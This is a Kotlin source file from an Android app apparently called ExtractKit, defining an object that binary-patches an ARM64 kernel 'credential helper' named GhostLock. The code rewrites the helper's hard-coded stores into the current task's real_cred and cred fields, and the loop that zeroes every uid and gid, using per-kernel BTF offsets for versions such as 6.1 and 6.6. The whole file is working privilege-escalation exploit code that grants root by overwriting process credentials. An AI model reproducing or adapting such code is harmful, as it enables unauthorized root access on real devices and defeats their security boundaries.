package com.extractkit.app

/**
 * Offline/on-device preparation of the tiny GhostLock credential helper.
 *
 * The original helper stores the initial cred into current->real_cred/cred at
 * hard-coded offsets.  A calibrated BTF layout is already retained by
 * EkSymsStore; use its task_struct and cred fields to rewrite the two task
 * stores and, when padding precedes uid (e.g. 6.6), the usage post-increment
 * that bounds the identity-zeroing loop.  Original ELF words are strict guards:
 * any changed helper is
 * left untouched and the caller can fail closed.
 */
internal object Ek98937Root {
    private const val REAL_STORE = 0x88
    private const val CRED_STORE = 0x8c
    private const val POSTINC_USAGE = 0x6c
    private const val ORIGINAL_REAL = 0xf9041c22.toInt() // str x2, [x1, #0x838]
    private const val ORIGINAL_CRED = 0xf9042022.toInt() // str x2, [x1, #0x840]
    private const val ORIGINAL_POSTINC = 0xb8024423.toInt() // str w3, [x1], #0x24
    private val CRED_IDS = listOf("uid", "gid", "suid", "sgid", "euid", "egid", "fsuid", "fsgid")

    private fun getInt(b: ByteArray, off: Int): Int =
        (b[off].toInt() and 0xff) or ((b[off + 1].toInt() and 0xff) shl 8) or
        ((b[off + 2].toInt() and 0xff) shl 16) or ((b[off + 3].toInt() and 0xff) shl 24)

    private fun putInt(b: ByteArray, off: Int, v: Int) {
        b[off] = v.toByte(); b[off + 1] = (v ushr 8).toByte()
        b[off + 2] = (v ushr 16).toByte(); b[off + 3] = (v ushr 24).toByte()
    }

    private fun offset(layout: Map<String, String>, key: String): Int? {
        val raw = layout[key] ?: return null
        if (!raw.matches(Regex("^0x[0-9a-f]+$"))) return null
        val v = raw.removePrefix("0x").toLongOrNull(16) ?: return null
        // str x2,[x1,#imm12*8]: unsigned, naturally aligned, at most 32760.
        if (v < 0 || v > 0x7ff8L || (v and 7L) != 0L) return null
        return v.toInt()
    }

    private fun store(byteOffset: Int): Int = 0xF9000000.toInt() or ((byteOffset ushr 3) shl 10) or 0x22

    /** Returns a patched copy, or null when the BTF layout is incomplete or the helper is not the known original. */
    fun patch(source: ByteArray, layout: Map<String, String>?): ByteArray? {
        if (layout == null || source.size <= CRED_STORE + 3) return null
        val real = offset(layout, "task_real_cred") ?: return null
        val cred = offset(layout, "task_cred") ?: return null
        if (real == cred) return null
        // g17/6.1: usage@0, uid@4 ... fsgid@0x20. Some 6.6 images insert padding at 4:
        // usage@0, uid@8 ... fsgid@0x24. The helper stores usage=4 at x2, then walks
        // x0 from x2+4 (ELF relocation) to x1=x2+postincrement, zeroing every word.
        // End the walk at uid+0x20, covering any padding before uid and all eight IDs.
        // Keeping the relocations untouched also keeps the +4 page calculation valid.
        fun credId(member: String): Int {
            val key = "cred_$member"
            val raw = layout[key] ?: return -1
            if (!raw.matches(Regex("^0x[0-9a-f]+$"))) return -1
            val v = raw.removePrefix("0x").toLongOrNull(16) ?: return -1
            return if (v in 0..Int.MAX_VALUE) v.toInt() else -1
        }
        if (credId("usage") != 0) return null
        val uid = credId("uid")
        if (uid < 4 || (uid and 3) != 0 || uid > 0xdc) return null
        for ((i, member) in CRED_IDS.withIndex()) if (credId(member) != uid + i * 4) return null
        val postinc = uid + 0x20 // signed imm9, 0x24..0xfc for the accepted range
        val expectedPostinc = (ORIGINAL_POSTINC and (0x1ff shl 12).inv()) or (postinc shl 12)
        if (getInt(source, REAL_STORE) != ORIGINAL_REAL || getInt(source, CRED_STORE) != ORIGINAL_CRED ||
            getInt(source, POSTINC_USAGE) != ORIGINAL_POSTINC) return null
        val out = source.copyOf()
        putInt(out, REAL_STORE, store(real))
        putInt(out, CRED_STORE, store(cred))
        if (postinc != 0x24) putInt(out, POSTINC_USAGE, expectedPostinc)
        return out
    }
}
